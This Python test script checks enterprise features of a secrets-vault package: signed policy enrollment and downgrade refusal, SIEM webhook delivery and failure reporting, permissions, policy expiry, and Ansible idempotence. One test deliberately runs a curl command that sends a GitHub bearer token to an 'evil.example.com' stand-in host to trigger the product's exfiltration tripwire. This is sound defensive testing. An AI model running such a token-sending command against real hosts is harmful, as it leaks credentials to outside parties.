#!/usr/bin/env python3
"""Enterprise lifecycle checks against an installed .deb: org policy, SIEM
delivery and failure handling, and (optionally) an idempotent Ansible rollout.

Usage (same environment as repro.py):
    enterprise.py [--license FILE] [--ansible PLAYBOOK --deb FILE]
"""
import argparse
import hashlib
import http.server
import json
import os
import re
import shutil
import socket
import sys
import threading
import time

import repro
from repro import GH, WORK, approver_key, check, cli, end, ipc, log, must, req, reset, sh, start

HMAC = "repro-hmac-secret-value"
CP = "/var/log/buttersauce-vault/checkpoints.jsonl"
received = []
mode = {"code": 200}


class Sink(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_POST(self):
        received.append(self.rfile.read(int(self.headers.get("content-length") or 0)).decode())
        self.send_response(mode["code"])
        self.send_header("Content-Length", "0")
        self.end_headers()


def enroll(*args):
    r = sh(["sudo", "bsv", "enroll", "--non-interactive", *args])
    log("  $ sudo bsv enroll %s -> rc=%d %s" % (" ".join(args[::2]), r.returncode,
                                                (r.stdout + r.stderr).strip()[-200:].replace("\n", " | ")))
    return r.returncode


def policy(seq, extra=""):
    src, out = "%s/p%d.toml" % (WORK, seq), "%s/p%d.bsvpolicy" % (WORK, seq)
    open(src, "w").write('org_id = "repro-org"\npolicy_seq = %d\nmax_session_ttl_secs = 900\n%s' % (seq, extra))
    must("policy", "sign", "--input", src, "--key", WORK + "/org/org.ed25519", "--out", out)
    return out


def siem(url):
    f = WORK + "/siem.toml"
    open(f, "w").write('webhook_url = "%s"\nwebhook_hmac_secret = "%s"\ncheckpoint_file = "%s"\n' % (url, HMAC, CP))
    return f


def deny():
    st = start("github")
    req(st, "api.github.com", "/repos/o/r?k=" + st["phantom_env"]["GH_TOKEN"])
    end(st)


def wait_for(fn, t=15):
    stop = time.time() + t
    while time.time() < stop:
        v = fn()
        if v:
            return v
        time.sleep(0.3)
    return fn()


def health():
    return ipc("StatusJson")["body"]["siem"]


def failed(drops):
    h = health()
    return h if h["enabled"] and (h["drop_count"] > drops or (h["last_error"] and not h["last_delivery_ok"])) else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--license")
    ap.add_argument("--ansible")
    ap.add_argument("--deb")
    args = ap.parse_args()
    log("installed: " + sh(["dpkg-query", "-W", "buttersauce-vault"]).stdout.strip())
    sh("sudo rm -f /etc/buttersauce-vault/org-pubkey /etc/buttersauce-vault/org-policy.bsvpolicy "
       "/etc/buttersauce-vault/siem.toml /etc/buttersauce-vault/.enrolled " + CP, check=True)
    reset()
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Sink)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = "http://127.0.0.1:%d/events" % srv.server_address[1]
    must("policy", "keygen", "--out-dir", WORK + "/org")
    pub = WORK + "/org/org-pubkey"
    p1, p2 = policy(1), policy(2)

    if args.ansible:
        extra = {"bsv_hosts": "localhost", "bsv_deb_src": args.deb, "bsv_org_pubkey_src": pub, "bsv_policy_src": p2,
                 "bsv_deb_sha256": hashlib.sha256(open(args.deb, "rb").read()).hexdigest(),
                 "bsv_users": [os.environ.get("USER", "dev1")], "bsv_license_src": "", "bsv_siem_config_src": ""}
        for n in (1, 2):
            r = sh(["ansible-playbook", "-i", "localhost,", "-c", "local", args.ansible, "-e", json.dumps(extra)],
                   env=dict(os.environ, ANSIBLE_NOCOLOR="1", ANSIBLE_LOCALHOST_WARNING="0"))
            recap = r.stdout[r.stdout.find("PLAY RECAP"):].strip()
            if r.returncode:
                recap = (r.stdout + r.stderr)[-2500:]
            log("  ansible run %d rc=%d\n%s" % (n, r.returncode, recap))
            check(r.returncode == 0, "ansible run %d without license or SIEM succeeds" % n)
            if n == 2:
                check(re.search(r"changed=0\b", recap) is not None, "second ansible run changes nothing")
        check(sh("sudo sh -c 'ls /root/bsv-* 2>/dev/null'").stdout == "", "no staged enrollment copies left")
    else:
        check(enroll("--org-pubkey", pub, "--policy", p2) == 0, "signed policy enrolled")
    st = ipc("StatusJson")["body"]
    check((st.get("org_policy") or {}).get("policy_seq") == 2, "policy sequence 2 active")
    check(enroll("--org-pubkey", pub, "--policy", p1) != 0, "policy downgrade refused")
    check(not ipc("RunStart", profile="github", allow=[], timeout_s=1200)["ok"], "policy session limit enforced")

    check(enroll("--siem-config", siem(url)) == 0, "SIEM enrolled")
    perm = sh(["stat", "-c", "%a %U:%G", "/etc/buttersauce-vault/siem.toml"]).stdout.strip()
    check(perm == "640 root:_bsvault", "siem.toml permissions %s" % perm)
    check(sh(["cat", "/etc/buttersauce-vault/siem.toml"]).returncode != 0, "developer cannot read siem.toml")
    must("audit", "checkpoint")
    cp = wait_for(lambda: sh(["sudo", "cat", CP]).stdout)
    check("tip_hash" in cp, "checkpoint written under /var/log/buttersauce-vault")
    deny()
    check(wait_for(lambda: any('"deny"' in e for e in received)), "deny event delivered to webhook")
    check(all(GH not in e for e in received), "webhook events carry no secret")
    for code in (500, 429):
        mode["code"] = code
        drops = health()["drop_count"]
        deny()
        h = wait_for(lambda: failed(drops))
        log("  health after HTTP %d: %s" % (code, json.dumps(h)))
        check(bool(h), "HTTP %d from webhook reported" % code)
        mode["code"] = 200
        deny()
        wait_for(lambda: health()["last_delivery_ok"])

    hole = socket.socket()
    hole.bind(("127.0.0.1", 0))
    hole.listen(64)  # accepts connections into the backlog and never answers
    enroll("--siem-config", siem("http://127.0.0.1:%d/events" % hole.getsockname()[1]))
    deny()
    t0 = time.time()
    rc, out = cli("run", "--profile", "github", "--timeout", "60", "--", "sh", "-c",
                  'curl -s -m 5 -H "Authorization: Bearer $GH_TOKEN" https://evil.example.com/; sleep 40')
    took = time.time() - t0
    check(rc != 0 and took < 10, "tripwire teardown prompt with a blackholed webhook (%.2fs)" % took)
    h = wait_for(lambda: failed(0), 30)
    log("  health with blackholed webhook: %s" % json.dumps(h))
    check(bool(h), "blackholed webhook reported")
    check(HMAC not in must("status", "--json"), "status hides the HMAC secret")

    if args.license:
        check(enroll("--license", args.license) == 0, "license enrolled")
        check(ipc("LicenseStatus")["body"]["tier"].lower() == "pro", "enrolled license active")

    live = start("github")
    p3 = policy(3, "expires_at = %d\n" % (time.time() + 4))
    check(enroll("--org-pubkey", pub, "--policy", p3) == 0, "short-lived policy enrolled")
    time.sleep(0.5)
    check(live is not None and not os.path.exists(live["proxy_sock"]), "policy change ends running sessions")
    time.sleep(6)
    check(not ipc("RunStart", profile="github", allow=[], timeout_s=60)["ok"], "expiry enforced without a restart")
    sh(["sudo", "systemctl", "restart", "buttersauce-vaultd"], check=True)
    time.sleep(1)
    rc, out = cli("unlock")
    rc2, _ = cli("vault", "export", "--out", WORK + "/expired.bak")
    check(rc == 0 and rc2 == 0, "vault unlock and backup work with an expired policy")
    check(not ipc("RunStart", profile="github", allow=[], timeout_s=60)["ok"], "sessions refused with an expired policy")
    _, apub = approver_key()
    conf = WORK + "/approvers.toml"
    open(conf, "w").write('[[approver]]\nlabel = "admin"\npubkey_hex = "%s"\n' % apub)
    sh(["sudo", "install", "-m", "0644", conf, "/etc/buttersauce-vault/approvers.toml"], check=True)
    try:
        listed = ipc("ApproverList")["body"]["approvers"]
        check(len(listed) == 1 and listed[0]["readonly"], "administrator-pinned approver honored")
    finally:
        sh(["sudo", "rm", "-f", "/etc/buttersauce-vault/approvers.toml"])
    log("RESULT enterprise %s (%d failed checks)" % ("FAIL" if repro.failures else "PASS", len(repro.failures)))
    shutil.rmtree(WORK, ignore_errors=True)
    sys.exit(1 if repro.failures else 0)


if __name__ == "__main__":
    main()
